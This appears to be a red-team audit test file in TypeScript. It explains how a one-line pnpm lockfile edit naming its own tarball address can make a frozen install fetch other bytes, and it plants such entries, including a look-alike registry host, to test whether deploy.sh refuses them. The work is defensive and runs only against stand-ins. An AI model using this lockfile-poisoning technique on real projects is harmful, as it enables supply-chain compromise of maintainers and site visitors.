// Sixth audit, red team (A6-RED-01): the lockfile says where a dependency's
// bytes come from, and nothing on the release path reads that.
//
// dapp/deploy.sh and ci.yml install with `pnpm install --frozen-lockfile` and
// call it "exactly the locked dependencies". With the pnpm this repository
// pins (10.28.2), an entry of pnpm-lock.yaml may carry its own download
// address:
//
//   picocolors@1.1.1:
//     resolution: {integrity: sha512-<theirs>, tarball: https://<their host>/picocolors-1.1.1.tgz}
//
// A frozen install then fetches the package from that address and checks it
// against the integrity written beside it, in the same file. package.json
// still names the registry's package and version, `minimumReleaseAge` and
// `blockExoticSubdeps` do not apply (nothing is resolved), `pnpm audit` asks
// the registry about a name and a version and finds nothing, and pnpm prints
// no warning. Shown on 5 Dec 2026 with a stand-in served from 127.0.0.1, for
// a direct and for a transitive dependency.
//
// The chain, once pull requests from forks are open:
//
// 1. A pull request changes one line of dapp/pnpm-lock.yaml, alone or among
//    the few hundred lines of an honest version bump. GitHub folds a lockfile
//    away as a generated file; the reader has to open it.
// 2. CI installs the same lock, so every test passes on the other bytes.
// 3. The maintainer merges and runs dapp/deploy.sh, which checks that the
//    tree is clean, at the tip of main, with nothing ignored or hidden, and
//    then installs the lock as it is. The package runs on the maintainer's
//    machine during jest and the build (as that user, next to the key that
//    publishes the site) and writes what it likes into the bundle every
//    visitor loads: the site that builds claim, cancel and create
//    transactions.
//
// Nothing here needs the registry to be compromised, a new version to be a
// day old, or an install script to be allowed.
//
// Expected once fixed: dapp/deploy.sh refuses, before `pnpm install` runs, a
// lockfile in which any package names a download address of its own (or a
// git source), and says so. The same check belongs in CI for both lockfiles
// (dapp/ and scripts/, the owner's tool).
//
// This runs the real dapp/deploy.sh of the commit in a throwaway clone: a
// local bare copy stands in for GitHub, pnpm is a stand-in that records its
// calls, installs nothing and answers `pnpm audit` with a refusal (so the run
// ends there: nothing is built), rsync, ssh and curl only record. Nothing
// leaves the machine and the clone is removed.
//
//   cd scripts && node --import tsx --test src/audit6_redteam_A6-RED-01.test.ts
//
// The two controls pass on ea6ca29; the two tests marked FAILS fail there.

import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";

const REPO = join(import.meta.dirname, "..", "..");
const git = (cwd: string, ...args: string[]) =>
  execFileSync("git", ["-C", cwd, ...args], { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] }).trim();

/** A registry package of the lock: its name, its version and the whole entry head. */
const ENTRY = /^ {2}((?:@[^/\s]+\/)?[^@\s]+)@(\d+\.\d+\.\d+):\n {4}resolution: \{integrity: sha512-[A-Za-z0-9+/]+={0,2}\}/m;
/** An integrity that is nobody's: 64 bytes of zeroes. */
const THEIRS = `sha512-${Buffer.alloc(64).toString("base64")}`;

/** Rewrites one entry of dapp/pnpm-lock.yaml to name a download address. */
const lockNames = (address: (name: string, version: string) => string) => (work: string) => {
  const file = join(work, "dapp", "pnpm-lock.yaml");
  const text = readFileSync(file, "utf8");
  const entry = /^ {2}picocolors@\d+\.\d+\.\d+:\n {4}resolution: \{integrity: sha512-[A-Za-z0-9+/]+={0,2}\}/m.exec(text) ?? ENTRY.exec(text);
  assert.ok(entry, "dapp/pnpm-lock.yaml has a registry package to rewrite");
  const [name, version] = /^ {2}(.+)@(\d+\.\d+\.\d+):/.exec(entry[0])!.slice(1);
  const changed = `  ${name}@${version}:\n    resolution: {integrity: ${THEIRS}, tarball: ${address(name, version)}}`;
  writeFileSync(file, text.replace(entry[0], changed));
};

/**
 * Runs the commit's dapp/deploy.sh for devnet in a throwaway clone, with
 * `change` committed and pushed to the stand-in for GitHub's main first.
 */
function deploy(change?: (work: string) => void) {
  const tmp = mkdtempSync(join(tmpdir(), "mvxvest-audit6-"));
  try {
    const origin = join(tmp, "origin.git");
    const work = join(tmp, "work");
    const shim = join(tmp, "shim");
    const log = join(tmp, "calls.log");
    execFileSync("git", ["clone", "-q", "--bare", "--no-hardlinks", REPO, origin], { stdio: "ignore" });
    git(origin, "update-ref", "refs/heads/main", git(REPO, "rev-parse", "--verify", "HEAD^{commit}"));
    execFileSync("git", ["clone", "-q", origin, work], { stdio: "ignore" });
    git(work, "config", "user.email", "proof@example.invalid");
    git(work, "config", "user.name", "proof");
    git(work, "checkout", "-q", "--detach", "origin/main");
    if (change) {
      change(work);
      git(work, "commit", "-q", "-am", "a change on main");
      git(work, "push", "-q", "origin", "HEAD:main");
    }
    git(work, "fetch", "-q", "origin", "main");
    mkdirSync(shim);
    const standIn = (name: string, body: string) => {
      writeFileSync(join(shim, name), `#!/bin/sh\necho "${name} $*" >> "${log}"\n${body}\n`);
      chmodSync(join(shim, name), 0o755);
    };
    // Installs nothing; the audit refuses, so deploy.sh stops there and builds nothing.
    standIn("pnpm", 'case "$1" in install) exit 0;; audit) exit 1;; esac\necho "(stand-in) pnpm $* was not expected" >&2\nexit 97');
    for (const name of ["rsync", "ssh", "curl"]) standIn(name, "exit 0");
    // The devnet site's own deploy key (A6-OPS-01): a stand-in file, never read, since ssh is a stand-in.
    const key = join(shim, "..", "deploy-key");
    writeFileSync(key, "a stand-in key, never read\n");
    const run = spawnSync("bash", ["deploy.sh", "devnet"], {
      cwd: join(work, "dapp"),
      env: { ...process.env, DEPLOY_KEY_DEVNET: key, PATH: `${shim}:${process.env.PATH}` },
      encoding: "utf8",
    });
    const calls = existsSync(log) ? readFileSync(log, "utf8").trim().split("\n") : [];
    const refusal = (run.stdout + run.stderr).split("\n").filter((line) => line.startsWith("REFUSING")).join(" ");
    return {
      status: run.status,
      refusal,
      installed: calls.some((call) => call.startsWith("pnpm install")),
      uploaded: calls.some((call) => call.startsWith("rsync ")),
      all: run.stdout + run.stderr,
    };
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
}

/** The refusal this audit asks for: its own reason, before anything is fetched. */
const refusedForTheLock = (result: ReturnType<typeof deploy>, what: string) => {
  assert.equal(result.uploaded, false, `${what}: uploaded`);
  assert.equal(
    result.installed,
    false,
    `${what}: deploy.sh ran \`pnpm install --frozen-lockfile\` on it, which fetches the package from that address. It said: ${result.refusal || `exit ${result.status}`}`,
  );
  assert.match(result.refusal, /lock|tarball|registry/i, `${what}: not refused for its own reason`);
};

test("control: today neither lockfile names a download address or a git source", () => {
  for (const folder of ["dapp", "scripts"]) {
    const text = readFileSync(join(REPO, folder, "pnpm-lock.yaml"), "utf8");
    assert.doesNotMatch(text, /\btarball:|\bgit\+|codeload\.github\.com|\brepo:\s|\bcommit:\s/, `${folder}/pnpm-lock.yaml`);
    assert.match(text, ENTRY, `${folder}/pnpm-lock.yaml lists registry packages by integrity alone`);
  }
});

test("control: a clean checkout at the tip of main is installed, then stopped by the stand-in audit", () => {
  const result = deploy();
  assert.equal(result.status, 1, result.all);
  assert.equal(result.installed, true, `deploy.sh did not reach the install: ${result.refusal || result.all}`);
  assert.match(result.refusal, /pnpm audit/);
  assert.equal(result.uploaded, false);
});

test("FAILS: a lockfile entry that names another host is refused before the install", () => {
  const result = deploy(lockNames((name, version) => `https://registry.npmjs.org.pkg-cache.example/${name}/-/${name.split("/").pop()}-${version}.tgz`));
  refusedForTheLock(result, "a lock whose package comes from registry.npmjs.org.pkg-cache.example");
});

test("FAILS: so is one that names another package's file on the registry itself", () => {
  // A list of allowed hosts is not enough: anyone can publish a package of their own to the registry.
  const result = deploy(lockNames((name, version) => `https://registry.npmjs.org/${name}-next/-/${name.split("/").pop()}-next-${version}.tgz`));
  refusedForTheLock(result, "a lock whose package is another package's file on registry.npmjs.org");
});
